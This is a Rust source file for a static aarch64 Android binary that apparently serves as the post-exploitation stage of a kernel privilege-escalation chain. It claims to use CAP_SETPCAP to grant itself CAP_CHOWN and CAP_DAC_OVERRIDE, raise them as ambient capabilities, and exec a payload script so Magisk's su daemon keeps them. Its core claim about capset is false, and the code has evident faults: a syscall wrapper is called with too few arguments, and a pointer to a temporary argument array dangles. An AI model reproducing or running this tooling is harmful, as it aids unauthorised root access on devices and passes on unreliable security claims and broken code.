// rootbeer_caps — raise CAP_CHOWN + CAP_DAC_OVERRIDE and re-exec a command.
//
// Why this exists:
//   The CVE-2026-98260 primitive gives uid 0 with CAP_SETPCAP, but its write
//   value has the low two capability bits cleared, so the root child starts
//   without CAP_CHOWN / CAP_DAC_OVERRIDE. Magisk's su prompt creates a FIFO and
//   chowns it to the manager UID; without CAP_CHOWN that chown fails and the
//   prompt is silently denied. It also cannot write /cache/magisk.log or the
//   PackageManager package-restrictions file.
//
//   CAP_SETPCAP is still in the permitted set. capset(2) allows a process with
//   CAP_SETPCAP to ADD capabilities to its permitted set (the bounding set only
//   limits file capabilities at exec time). We add the two missing bits in two
//   steps (permitted first, then inheritable), raise them into the ambient set,
//   and exec. Ambient caps survive exec, so magiskd and its children have them.
//
// Static no_std aarch64 binary; raw syscalls only, no libc.

#![no_std]
#![no_main]

use core::arch::{asm, global_asm};

const SYS_CAPGET: usize = 90;
const SYS_CAPSET: usize = 91;
const SYS_PRCTL: usize = 167;
const SYS_EXECVE: usize = 221;
const SYS_WRITE: usize = 64;
const SYS_OPENAT: usize = 56;
const SYS_CLOSE: usize = 57;
const SYS_EXIT: usize = 93;

const AT_FDCWD: usize = (-100isize) as usize;
const O_WRONLY: usize = 1;
const O_CREAT: usize = 0o100;
const O_TRUNC: usize = 0o1000;

const PR_CAP_AMBIENT: usize = 47;
const PR_CAP_AMBIENT_RAISE: usize = 2;
const LINUX_CAPABILITY_VERSION_3: u32 = 0x2008_0522;

const CAP_CHOWN: u32 = 0;
const CAP_DAC_OVERRIDE: u32 = 1;

const LOG_PATH: &[u8] = b"/data/local/tmp/rootbeer_caps.log\0";
const MARKER: &[u8] = b"ROOTBEER_CAPS_READY=1\0";
const DEFAULT_PATH: &[u8] = b"/system/bin/sh\0";
const DEFAULT_ARG: &[u8] = b"/data/local/tmp/session.sh\0";

#[repr(C)]
struct CapHeader {
    version: u32,
    pid: i32,
}

#[repr(C)]
#[derive(Clone, Copy, Default)]
struct CapData {
    effective: u32,
    permitted: u32,
    inheritable: u32,
}

#[inline(always)]
unsafe fn sys(
    n: usize,
    a1: usize,
    a2: usize,
    a3: usize,
    a4: usize,
    a5: usize,
) -> isize {
    let ret: isize;
    asm!(
        "svc #0",
        inlateout("x0") a1 as isize => ret,
        in("x1") a2,
        in("x2") a3,
        in("x3") a4,
        in("x4") a5,
        in("x8") n,
        options(nostack)
    );
    ret
}

unsafe fn log(msg: &[u8]) {
    let fd = sys(
        SYS_OPENAT,
        AT_FDCWD,
        LOG_PATH.as_ptr() as usize,
        O_WRONLY | O_CREAT | O_TRUNC,
        0o644,
    );
    if fd >= 0 {
        sys(SYS_WRITE, fd as usize, msg.as_ptr() as usize, msg.len());
        sys(SYS_CLOSE, fd as usize, 0, 0, 0, 0);
    }
}

unsafe fn get_caps(data: &mut [CapData; 2]) -> bool {
    let mut hdr = CapHeader {
        version: LINUX_CAPABILITY_VERSION_3,
        pid: 0,
    };
    sys(
        SYS_CAPGET,
        &mut hdr as *mut CapHeader as usize,
        data.as_mut_ptr() as usize,
        0,
        0,
        0,
    ) == 0
}

unsafe fn set_caps(eff: u64, perm: u64, inh: u64) -> bool {
    let mut hdr = CapHeader {
        version: LINUX_CAPABILITY_VERSION_3,
        pid: 0,
    };
    let data = [
        CapData {
            effective: eff as u32,
            permitted: perm as u32,
            inheritable: inh as u32,
        },
        CapData {
            effective: (eff >> 32) as u32,
            permitted: (perm >> 32) as u32,
            inheritable: (inh >> 32) as u32,
        },
    ];
    sys(
        SYS_CAPSET,
        &mut hdr as *mut CapHeader as usize,
        data.as_ptr() as usize,
        0,
        0,
        0,
    ) == 0
}

unsafe fn raise_ambient(cap: u32) -> bool {
    sys(
        SYS_PRCTL,
        PR_CAP_AMBIENT,
        PR_CAP_AMBIENT_RAISE,
        cap as usize,
        0,
        0,
    ) == 0
}

unsafe fn raise_caps() -> bool {
    let mut data = [CapData::default(); 2];
    if !get_caps(&mut data) {
        return false;
    }
    let eff = (data[0].effective as u64) | ((data[1].effective as u64) << 32);
    let perm = (data[0].permitted as u64) | ((data[1].permitted as u64) << 32);
    let inh = (data[0].inheritable as u64) | ((data[1].inheritable as u64) << 32);

    let add: u64 = (1u64 << CAP_CHOWN) | (1u64 << CAP_DAC_OVERRIDE);

    // Step 1: add the bits to permitted/effective. CAP_SETPCAP lets us do this.
    if !set_caps(eff | add, perm | add, inh) {
        return false;
    }
    // Step 2: now that they are permitted, add them to inheritable as well.
    if !set_caps(eff | add, perm | add, inh | add) {
        return false;
    }
    // Step 3: ambient caps survive execve.
    if !raise_ambient(CAP_CHOWN) {
        return false;
    }
    if !raise_ambient(CAP_DAC_OVERRIDE) {
        return false;
    }
    true
}

global_asm!(
    ".global _start",
    "_start:",
    "mov x0, sp",
    "b rootbeer_start",
);

#[no_mangle]
pub unsafe extern "C" fn rootbeer_start(sp: *const usize) -> ! {
    let argc = *sp;
    let argv = sp.add(1) as *const *const u8;
    let envp = sp.add(1 + argc + 1) as *const *const u8;

    let caps_ok = raise_caps();
    log(if caps_ok {
        b"caps-raised\n"
    } else {
        b"caps-failed\n"
    });

    // Build a new environment: copy the original and append our marker. This
    // keeps ANDROID_ROOT/ANDROID_DATA/PATH that the payload's tools expect.
    let mut env: [*const u8; 128] = [core::ptr::null(); 128];
    let mut n = 0usize;
    if !envp.is_null() {
        let mut i = 0usize;
        while i < 127 {
            let p = *envp.add(i);
            if p.is_null() {
                break;
            }
            // Skip an existing marker so getenv() sees exactly one value.
            let mut is_marker = true;
            let mut j = 0usize;
            while j + 1 < MARKER.len() {
                if *p.add(j) != MARKER[j] {
                    is_marker = false;
                    break;
                }
                j += 1;
            }
            if !is_marker {
                env[n] = p;
                n += 1;
            }
            i += 1;
        }
    }
    env[n] = MARKER.as_ptr();
    n += 1;
    env[n] = core::ptr::null();

    let (path, new_argv): (*const u8, *const *const u8) = if argc >= 2 {
        (*argv.add(1), argv.add(1))
    } else if argc == 1 {
        (
            DEFAULT_PATH.as_ptr(),
            [DEFAULT_PATH.as_ptr(), DEFAULT_ARG.as_ptr(), core::ptr::null()].as_ptr(),
        )
    } else {
        (
            DEFAULT_PATH.as_ptr(),
            [DEFAULT_PATH.as_ptr(), DEFAULT_ARG.as_ptr(), core::ptr::null()].as_ptr(),
        )
    };

    sys(
        SYS_EXECVE,
        path as usize,
        new_argv as usize,
        env.as_ptr() as usize,
        0,
        0,
    );
    log(b"exec-failed\n");
    sys(SYS_EXIT, 1, 0, 0, 0, 0);
    loop {}
}

#[panic_handler]
fn panic(_: &core::panic::PanicInfo) -> ! {
    unsafe {
        log(b"panic\n");
        sys(SYS_EXIT, 2, 0, 0, 0, 0);
    }
    loop {}
}
